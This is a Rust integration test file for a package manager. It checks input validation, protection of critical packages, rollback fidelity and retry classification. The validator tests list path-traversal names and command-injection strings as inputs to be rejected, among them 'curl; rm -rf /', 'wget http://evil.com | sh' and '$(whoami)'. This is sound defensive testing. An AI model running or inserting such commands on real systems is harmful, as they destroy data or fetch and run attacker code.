// tests/integration/security_and_resiliency_tests.rs

use shall::app::sync::guard::GuardScope;
use shall::app::sync::planner::{ChangePlanner, HostBackends, PlanScope};
use shall::core::executor::DryRunOutput;
use shall::core::{Error, GraphAction, Transaction, TransactionConfig, Validator};
use std::collections::HashMap;

use crate::mock_providers::{create_dummy_spec, TestKernel};

// ============================================================================
// SECURITY VALIDATION TESTS (Validator Layer)
// ============================================================================

#[test]
fn test_validator_blocks_path_traversal_attempts() {
    let dangerous_names = vec![
        "../../etc/shadow",
        "..\\..\\windows\\system32",
        "pkg/../../tmp/evil",
        "../secret.txt",
        "/etc/passwd",
    ];

    for name in dangerous_names {
        let res = Validator::validate_package_name(name);
        assert!(
            res.is_err(),
            "Security Failure: Validator allowed traversal in: {}",
            name
        );
        match res {
            Err(Error::Validation(msg)) => assert!(
                msg.contains("Path traversal") || msg.contains("Invalid characters"),
                "Error should identify security violation: {}",
                msg
            ),
            other => panic!(
                "expected a Validation error for a traversal name, got {:?}",
                other.err()
            ),
        }
    }
}

#[test]
fn test_validator_blocks_command_injection_syntax() {
    let dangerous_inputs = vec![
        "curl; rm -rf /",
        "wget http://evil.com | sh",
        "$(whoami)",
        "pkgname&sleep 10",
        "pkg`id`",
        "pkg > /dev/sda",
    ];

    for input in dangerous_inputs {
        let res = Validator::validate_package_name(input);
        assert!(
            res.is_err(),
            "Security Failure: Validator allowed injection in name: {}",
            input
        );
    }
}

#[test]
fn test_validator_permits_safe_modern_names() {
    let safe_names = vec![
        "@scoped/package",
        "my-tool_v1.0.5",
        "github.com/shall/manager",
        "google-cloud-sdk",
        "dotnet-runtime-6.0",
    ];

    for name in safe_names {
        assert!(
            Validator::validate_package_name(name).is_ok(),
            "Validator incorrectly blocked legitimate name: {}",
            name
        );
    }
}

// ============================================================================
// RESILIENCY & INTEGRITY TESTS (Planner & Transaction Layer)
// ============================================================================

#[tokio::test]
async fn test_planner_protects_mission_critical_closure() {
    let kernel = TestKernel::new().await;

    {
        let mut state = kernel.state.lock().await;
        state.add("apt", "sudo", None, Default::default(), "test", None);
        state.add(
            "apt",
            "linux-image-generic",
            None,
            Default::default(),
            "test",
            None,
        );
    }

    let desired = HashMap::new();

    let mut config = (*kernel.app.config).clone();
    config.guard.protected_packages.push("sudo".to_string());
    config
        .guard
        .protected_packages
        .push("linux-image-generic".to_string());

    let state_guard = kernel.state.lock().await;
    let planner = ChangePlanner::new(kernel.app.registry.clone(), &state_guard, &config);

    let plan = planner
        .plan(&desired, PlanScope::Whole(HostBackends::default()))
        .await
        .expect("Planning failed");

    for node in plan.graph.node_weights() {
        if let GraphAction::Remove { name, .. } = node {
            assert!(
                name != "sudo",
                "CRITICAL: Planner scheduled protected package 'sudo' for removal!"
            );
            assert!(
                !name.contains("linux-image"),
                "CRITICAL: Planner scheduled protected kernel for removal!"
            );
        }
    }
}

#[tokio::test]
async fn test_transaction_atomic_rollback_fidelity() {
    let kernel = TestKernel::new().await;

    let spec_a = create_dummy_spec("pkg-a", "brew", None);
    let spec_b = create_dummy_spec("pkg-b", "brew", None);

    kernel
        .mock_executor
        .set_response("brew install -- pkg-a", Ok(DryRunOutput::default().into()));

    // Stated rather than fallen through (`#162`): the commands this test provokes on the mock
    // machine, each with the empty answer it used to receive from silence instead.
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-a",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-b",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew install -- pkg-b",
        Err(Error::command_failed("Network Timeout")),
    );
    kernel.mock_executor.set_response(
        "brew uninstall -- pkg-a",
        Ok(DryRunOutput::default().into()),
    );

    let mut graph = petgraph::stable_graph::StableDiGraph::new();
    let a = graph.add_node(GraphAction::Install(spec_a));
    let b = graph.add_node(GraphAction::Install(spec_b));
    graph.add_edge(a, b, ());

    let mut tx = Transaction::with_config(
        graph,
        kernel.app.registry.clone(),
        kernel.app.journal.clone(),
        kernel.app.diagnostics.clone(),
        kernel.app.config.clone(),
        TransactionConfig::default(),
    )
    .guarded_by(crate::harness::reaped_for_a_test(GuardScope::Remove).await);

    let result = tx.execute().await;

    assert!(
        result.is_err(),
        "Transaction should have reported failure when dependency B failed"
    );

    let calls: Vec<String> = kernel.mock_executor.get_calls().await;

    assert!(calls.iter().any(|c| c.contains("install -- pkg-b")));
    assert!(
        calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "Integrity Failure: Node A was not reverted after B failed. Log: {:?}",
        calls
    );
}

// ============================================================================
// ROLLBACK: A COMPENSATING ACTION IS A REMOVAL PATH (V.64)
// ============================================================================

/// What `brew info --json=v1` says about a formula that is installed at 1.0, and about one
/// that is not installed at all.
const INSTALLED_AT_1_0: &str =
    r#"[{"name":"pkg-a","versions":{"stable":"1.0"},"installed":[{"version":"1.0"}]}]"#;
const ABSENT: &str = "[]";

/// A two-node graph: `first` runs and succeeds, `second` fails, so rollback compensates
/// `first`. Returns every command that reached the machine, and what the transaction said.
async fn rollback_after_failure(
    kernel: &TestKernel,
    first: GraphAction,
    installed_before: Option<&str>,
) -> (Vec<String>, String) {
    // **The questions around the failure, stated rather than fallen through** (`#162`): brew knows
    // nothing about `pkg-b` — that is why the graph is installing it — and the compensation for
    // `first` is the same brew call, succeeding. Which one runs depends on what `first` is, so the
    // answer is registered for the verb the test actually gave it.
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-b",
        Ok(DryRunOutput::default().into()),
    );
    // A rolled-back **removal** puts the package back at the same call it was taken away with, so
    // both verbs run and both are stated here. A rolled-back *install* is undone differently
    // depending on what the machine held before (reverted, removed, or left alone because it is
    // protected), so each of those tests states its own two answers instead of the helper
    // guessing.
    if let GraphAction::Remove { .. } = &first {
        kernel
            .mock_executor
            .set_response("brew install -- pkg-a", Ok(DryRunOutput::default().into()));
        kernel.mock_executor.set_response(
            "brew uninstall -- pkg-a",
            Ok(DryRunOutput::default().into()),
        );
    }

    if let Some(json) = installed_before {
        let mut answer: std::process::Output = DryRunOutput::default().into();
        answer.stdout = json.as_bytes().to_vec();
        kernel
            .mock_executor
            .set_response("brew info --json=v1 -- pkg-a", Ok(answer));
    }
    kernel.mock_executor.set_response(
        "brew install -- pkg-b",
        Err(Error::command_failed("Network Timeout")),
    );

    let mut graph = petgraph::stable_graph::StableDiGraph::new();
    let a = graph.add_node(first);
    let b = graph.add_node(GraphAction::Install(create_dummy_spec(
        "pkg-b", "brew", None,
    )));
    graph.add_edge(a, b, ());

    let mut tx = Transaction::with_config(
        graph,
        kernel.app.registry.clone(),
        kernel.app.journal.clone(),
        kernel.app.diagnostics.clone(),
        kernel.app.config.clone(),
        TransactionConfig::default(),
    )
    .guarded_by(crate::harness::reaped_for_a_test(GuardScope::Remove).await);
    let err = tx
        .execute()
        .await
        .expect_err("the transaction must report the failure")
        .to_string();
    (kernel.mock_executor.get_calls().await, err)
}

/// The finding: a `@version=` change schedules an `Install` node for a package that is
/// already there, and rollback compensated every `Install` with a removal — so a failed
/// upgrade uninstalled the package instead of reverting it.
#[tokio::test]
async fn a_failed_upgrade_is_reverted_and_never_uninstalled() {
    let kernel = TestKernel::new().await;
    // The reinstall that reverts the upgrade, and the version it is asked for — the assertion
    // below is that no version is smuggled into the formula name, so the call is stated here
    // rather than read out of the mock's silence (`#162`).
    kernel
        .mock_executor
        .set_response("brew install -- pkg-a", Ok(DryRunOutput::default().into()));
    let (calls, _err) = rollback_after_failure(
        &kernel,
        GraphAction::Install(create_dummy_spec("pkg-a", "brew", None)),
        Some(INSTALLED_AT_1_0),
    )
    .await;

    assert!(
        !calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "rollback uninstalled a package the user already had: {:?}",
        calls
    );
    assert!(
        calls.iter().any(|c| c.contains("install -- pkg-a")),
        "rollback did not put pkg-a back at all: {:?}",
        calls
    );
    // **The version is not smuggled into the formula name** (`S85`/`Q53`). This assertion used
    // to read `install -- pkg-a@1.0`, and it was green over a rollback that could not have
    // worked: `pkg-a@1.0` is a *different formula's name* in Homebrew, so on a real Mac this
    // compensation answered *No available formula* and the rollback failed. A mock matches any
    // string, which is exactly why the fiction survived. brew cannot be asked for a version, so
    // the compensation puts the package back and says which version it could not restore.
    assert!(
        !calls.iter().any(|c| c.contains("pkg-a@")),
        "rollback built a versioned formula name that does not exist: {:?}",
        calls
    );
}

/// A rolled-back removal used to come back with `options: HashMap::new()` — so the package
/// returned at whatever is newest, and the pin the user declared was silently gone.
#[tokio::test]
async fn a_rolled_back_removal_comes_back_at_the_version_it_left_at() {
    let kernel = TestKernel::new().await;
    let (calls, _err) = rollback_after_failure(
        &kernel,
        GraphAction::Remove {
            name: "pkg-a".into(),
            backend: "brew".into(),
        },
        Some(INSTALLED_AT_1_0),
    )
    .await;

    assert!(
        calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "the removal node never ran: {:?}",
        calls
    );
    assert!(
        calls.iter().any(|c| c.contains("install -- pkg-a")),
        "the removal was never compensated: {:?}",
        calls
    );
    // As above: the compensation must not invent `pkg-a@1.0`, which names nothing in Homebrew.
    // What a *pinning* backend does with the same compensation is asserted at the argv layer —
    // `generic.rs`'s `version_pin_renders_native_syntax` and the per-backend assertions in
    // `registry.rs` — because that is where a version becomes a command line.
    assert!(
        !calls.iter().any(|c| c.contains("pkg-a@")),
        "the reinstall built a versioned formula name that does not exist: {:?}",
        calls
    );
}

/// `transaction.rs` had zero references to the guard: rollback's removals were issued at
/// execution time and never passed the plan-time gate, so `protected_packages` did not
/// apply to them. A guard on one path is a guard on nothing.
#[tokio::test]
async fn rollback_will_not_remove_a_protected_package() {
    let mut kernel = TestKernel::new().await;

    // Stated rather than fallen through (`#162`): the commands this test provokes on the mock
    // machine, each with the empty answer it used to receive from silence instead.
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-b",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew install -- pkg-a",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    let mut config = (*kernel.app.config).clone();
    config.guard.protected_packages.push("pkg-a".to_string());
    kernel.app.config = std::sync::Arc::new(config);

    let (calls, err) = rollback_after_failure(
        &kernel,
        GraphAction::Install(create_dummy_spec("pkg-a", "brew", None)),
        Some(ABSENT), // the case where rollback WOULD remove
    )
    .await;

    assert!(
        !calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "a protected package was removed by a rollback: {:?}",
        calls
    );
    let _ = err;
}

/// "I could not ask the manager" is not "the package was not installed". Read as absence, a
/// rollback deletes software this run never installed.
#[tokio::test]
async fn an_unreadable_prior_state_is_never_taken_for_absence() {
    let kernel = TestKernel::new().await;

    // Stated rather than fallen through (`#162`): the commands this test provokes on the mock
    // machine, each with the empty answer it used to receive from silence instead.
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-b",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew install -- pkg-a",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-a",
        Err(Error::command_failed("brew is wedged")),
    );
    let (calls, _err) = rollback_after_failure(
        &kernel,
        GraphAction::Install(create_dummy_spec("pkg-a", "brew", None)),
        None,
    )
    .await;

    assert!(
        !calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "rollback removed a package whose prior state it could not read: {:?}",
        calls
    );
}

/// A package that really was absent is still removed — the fix must not turn rollback off.
#[tokio::test]
async fn a_package_this_run_installed_is_still_removed() {
    let kernel = TestKernel::new().await;
    // The install this run performed, and the removal that undoes it — the second is this
    // test's subject, and both used to be read out of the mock's silence (`#162`).
    kernel
        .mock_executor
        .set_response("brew install -- pkg-a", Ok(DryRunOutput::default().into()));
    kernel.mock_executor.set_response(
        "brew uninstall -- pkg-a",
        Ok(DryRunOutput::default().into()),
    );
    let (calls, _err) = rollback_after_failure(
        &kernel,
        GraphAction::Install(create_dummy_spec("pkg-a", "brew", None)),
        Some(ABSENT),
    )
    .await;

    assert!(
        calls.iter().any(|c| c.contains("uninstall -- pkg-a")),
        "rollback left behind a package this run installed: {:?}",
        calls
    );
}

/// **Both halves of the third answer**, which is what replaced "the plan stops".
///
/// The chain that made this reachable from an ordinary sync: with `info()` failing open, every
/// managed package was scheduled as an Install, each succeeded trivially, and one later failure
/// rolled back across the whole set. The repair is not "read it as installed" either — that
/// reports `already up to date` over a declaration nobody looked at — but a third answer: nothing
/// is scheduled for a manager that could not answer, the declaration is named, and **the rest of
/// the machine's plan proceeds** (II.7b: one broken manager does not fail a sync).
#[tokio::test]
async fn a_manager_that_cannot_answer_schedules_nothing_and_names_the_declaration() {
    let kernel = TestKernel::new().await;

    // Stated rather than fallen through (`#162`): the commands this test provokes on the mock
    // machine, each with the empty answer it used to receive from silence instead.
    kernel.mock_executor.set_response(
        "brew list --versions",
        Ok(shall::core::executor::DryRunOutput::new().into()),
    );
    kernel.mock_executor.set_response(
        "brew info --json=v1 -- pkg-a",
        Err(Error::command_failed("brew is wedged")),
    );

    // npm's reader is `language`, not brew's JSON: `npm list -g --depth=0 --json` reports "no
    // packages" as an object with an empty `dependencies`, and `[]` is not JSON it recognises —
    // which is read as *unreadable*, not as an empty machine. So the answering manager is given
    // its own answer rather than the shared `ABSENT` default.
    let mut npm_empty: std::process::Output = shall::core::executor::DryRunOutput::new().into();
    npm_empty.stdout = br#"{"dependencies":{}}"#.to_vec();
    kernel
        .mock_executor
        .set_response("npm list -g --depth=0 --json", Ok(npm_empty));

    let mut desired: HashMap<String, Vec<shall::core::PackageSpec>> = HashMap::new();
    desired.insert(
        "brew".to_string(),
        vec![create_dummy_spec("pkg-a", "brew", None)],
    );
    // A second manager that answers — the mock's default is ABSENT — so "the plan stopped" is
    // distinguishable from "nothing was scheduled for the manager that failed".
    //
    // **This one is `npm`, not `apt`, and the reason is the host.** Rows in
    // `builtin_backends.toml` are gated by `os`, so `apt` is registered on a Linux runner and is
    // not registered on the macOS one — where the declaration below resolved to no backend at all,
    // nothing was planned for it, and the assertion that the rest of the machine proceeded failed
    // with "the manager that answered was not planned either". The test was green on Linux and red
    // on macOS for a reason that had nothing to do with the third answer it exists to check: it
    // was reading the runner's package managers instead of setting up the state it meant to set
    // up. `npm` carries no `os` gate, so the two-manager world this test builds is the same world
    // on every runner.
    desired.insert(
        "npm".to_string(),
        vec![create_dummy_spec("pkg-b", "npm", None)],
    );

    let state_guard = kernel.state.lock().await;
    let planner = ChangePlanner::new(
        kernel.app.registry.clone(),
        &state_guard,
        &kernel.app.config,
    );
    let changes = planner
        .plan(&desired, PlanScope::Whole(HostBackends::default()))
        .await
        .expect("a manager that cannot answer must not stop the plan");

    let reported: Vec<&shall::app::sync::planner::Skipped> = changes
        .skipped
        .iter()
        .filter(|s| s.kind == shall::app::sync::planner::SkipKind::CouldNotAsk)
        .collect();
    assert_eq!(
        reported.len(),
        1,
        "the declaration it could not read is not named: {:?}",
        changes.skipped
    );
    assert_eq!(reported[0].key, "brew:pkg-a");
    assert!(
        reported[0].reason.contains("could not say whether"),
        "the row does not say what went wrong: {}",
        reported[0].reason
    );
    assert!(
        !changes
            .graph
            .node_weights()
            .any(|action| matches!(action, GraphAction::Install(s) if s.name == "pkg-a")),
        "a manager that could not answer scheduled an install for a package it may already have"
    );
    assert!(
        changes
            .graph
            .node_weights()
            .any(|action| matches!(action, GraphAction::Install(s) if s.name == "pkg-b")),
        "the manager that answered was not planned either, so the plan really did stop. If this \
         fires on a runner whose package managers differ from the test's, check that the manager \
         named above still has no `os` gate in `builtin_backends.toml` — a gated row makes this \
         assertion a statement about the runner."
    );
}

// ============================================================================
// PARSER & RESOLVER ROBUSTNESS
// ============================================================================

/// A malformed spec is refused, and the refusal says what is wrong with it.
///
/// This test used to call the resolver on five bad inputs, `.ok()` every result, and assert
/// nothing at all — it passed whether the resolver refused them, accepted them, or was deleted.
/// The grammar's whole product is its 63 distinct hints; a resiliency test that does not read
/// the hint is testing that the process did not abort.
#[tokio::test]
async fn test_resolver_malformed_input_resiliency() {
    let kernel = TestKernel::new().await;
    let resolver = shall::app::sync::resolver::StateResolver::new(
        &kernel.app.config,
        kernel.app.registry.clone(),
        false,
    )
    .await;

    for (input, what_is_wrong) in [
        ("apt:", "a backend with no name"),
        (":curl", "a name with no backend"),
        ("@@@@", "no identity at all"),
        ("brew:vim@requires=", "an option with an empty value"),
    ] {
        let res = resolver.parse_and_probe_spec(input).await;
        let Err(e) = res else {
            panic!("`{input}` is {what_is_wrong} and the resolver accepted it: {res:?}");
        };
        let msg = e.to_string();
        // Every grammar refusal locates itself by ORIGIN rather than by quoting the line —
        // `<argument>` for something typed, `file:line` for a manifest. That is what a user
        // with a 300-line config needs, and quoting the text back would not give it to them.
        assert!(
            msg.contains("<argument>"),
            "the refusal for `{input}` does not name where the line came from: {msg:?}"
        );
        let (_, reason) = msg.split_once("<argument>: ").unwrap_or(("", ""));
        assert!(
            reason.len() > 10,
            "`{input}` is {what_is_wrong}, and the refusal gives no reason worth reading: \
             {msg:?}"
        );
    }

    // The control: a well-formed spec through the same path, so "everything is refused" is not
    // the explanation for the four assertions above.
    let good = resolver
        .parse_and_probe_spec("brew:vim")
        .await
        .expect("a well-formed spec must survive the path that refuses the malformed ones");
    assert_eq!(good.name, "vim");
    assert_eq!(good.backend, "brew");
    Validator::validate_package_name(&good.name)
        .expect("a name the grammar accepted must pass the validator");
}

// ============================================================================
// RETRY IS A DECISION ABOUT THE FAILURE, NOT A COUNT (§7)
// ============================================================================

/// Backoff long enough to be visible would make these tests sleep; the count is what is
/// under test, not the delay.
fn impatient() -> TransactionConfig {
    TransactionConfig {
        initial_backoff: std::time::Duration::from_millis(1),
        max_backoff: std::time::Duration::from_millis(2),
        auto_rollback: false,
        ..TransactionConfig::patient()
    }
}

/// How many times a single-node transaction actually asked the manager to install.
async fn attempts_for(
    kernel: &TestKernel,
    answer: shall::core::Result<std::process::Output>,
) -> usize {
    kernel
        .mock_executor
        .set_response("brew install -- pkg-a", answer);

    let mut graph = petgraph::stable_graph::StableDiGraph::new();
    graph.add_node(GraphAction::Install(create_dummy_spec(
        "pkg-a", "brew", None,
    )));

    let mut tx = Transaction::with_config(
        graph,
        kernel.app.registry.clone(),
        kernel.app.journal.clone(),
        kernel.app.diagnostics.clone(),
        kernel.app.config.clone(),
        impatient(),
    )
    // `LX-2`: a transaction that may remove needs a token the guard minted. This is a unit
    // test of the effector, which the token's own doc lists as a legitimate mint — threading a
    // real Config and BackendRegistry through here would prove nothing about the guard.
    .guarded_by(crate::harness::reaped_for_a_test(GuardScope::Remove).await);
    let _ = tx.execute().await;

    kernel
        .mock_executor
        .get_calls()
        .await
        .iter()
        .filter(|c| c.contains("install -- pkg-a"))
        .count()
}

/// The finding: install and remove both got `max_retries: 3` with backoff regardless of
/// whether the failure was retryable. A name no repository carries was retried like a held
/// lock, and the report arrived three backoffs late with the manager's lock held throughout.
#[tokio::test]
async fn a_permanent_failure_is_attempted_once() {
    let kernel = TestKernel::new().await;
    let attempts = attempts_for(
        &kernel,
        Err(Error::NoSuchPackage {
            name: "pkg-a".into(),
            message: "no repository carries it".into(),
        }),
    )
    .await;
    assert_eq!(attempts, 1, "a permanent failure must not be retried");
}

/// The other half: nothing about the fix may make a transient failure give up early.
#[tokio::test]
async fn a_transient_failure_is_retried_to_the_limit() {
    let kernel = TestKernel::new().await;
    let attempts = attempts_for(&kernel, Err(Error::RateLimit("try later".into()))).await;
    assert_eq!(
        attempts,
        (impatient().max_retries + 1) as usize,
        "a transient failure must still use every attempt"
    );
}

/// An unclassified failure keeps the behaviour it had before classification existed. A
/// wrong guess in this direction costs time; the other direction costs a working install.
#[tokio::test]
async fn an_unclassified_failure_still_retries() {
    let kernel = TestKernel::new().await;
    let attempts = attempts_for(
        &kernel,
        Err(Error::command_failed("something nobody named")),
    )
    .await;
    assert_eq!(attempts, (impatient().max_retries + 1) as usize);
}

/// End to end through the backend's own `ExitPolicy`: the manager exits non-zero and says
/// why, and the verdict is read off that — not off the error's text at the retry loop.
#[tokio::test]
async fn a_manager_that_says_the_name_is_wrong_is_believed_the_first_time() {
    let kernel = TestKernel::new().await;
    let attempts = attempts_for(
        &kernel,
        Ok(DryRunOutput::faulted(
            "Error: No available formula with the name \"pkg-a\".",
        )),
    )
    .await;
    assert_eq!(attempts, 1, "brew said the formula does not exist");
}

/// The twin: the same exit code, a complaint that says the network was the problem.
#[tokio::test]
async fn a_manager_that_says_the_network_failed_is_retried() {
    let kernel = TestKernel::new().await;
    let attempts = attempts_for(
        &kernel,
        Ok(DryRunOutput::faulted("curl: (28) Operation timed out")),
    )
    .await;
    assert_eq!(attempts, (impatient().max_retries + 1) as usize);
}

/// Removal is the sibling path, and it took the same uniform retry. A protected-package
/// refusal or a name the manager does not know must not loop either.
#[tokio::test]
async fn a_permanent_removal_failure_is_attempted_once() {
    let kernel = TestKernel::new().await;
    kernel.mock_executor.set_response(
        "brew uninstall -- pkg-a",
        Ok(DryRunOutput::faulted(
            "Error: No available formula with the name \"pkg-a\".",
        )),
    );

    let mut graph = petgraph::stable_graph::StableDiGraph::new();
    graph.add_node(GraphAction::Remove {
        name: "pkg-a".into(),
        backend: "brew".into(),
    });

    let mut tx = Transaction::with_config(
        graph,
        kernel.app.registry.clone(),
        kernel.app.journal.clone(),
        kernel.app.diagnostics.clone(),
        kernel.app.config.clone(),
        impatient(),
    )
    // `LX-2`: a transaction that may remove needs a token the guard minted. This is a unit
    // test of the effector, which the token's own doc lists as a legitimate mint — threading a
    // real Config and BackendRegistry through here would prove nothing about the guard.
    .guarded_by(crate::harness::reaped_for_a_test(GuardScope::Remove).await);
    let _ = tx.execute().await;

    let attempts = kernel
        .mock_executor
        .get_calls()
        .await
        .iter()
        .filter(|c| c.contains("uninstall -- pkg-a"))
        .count();
    assert_eq!(
        attempts, 1,
        "a permanent removal failure must not be retried"
    );
}
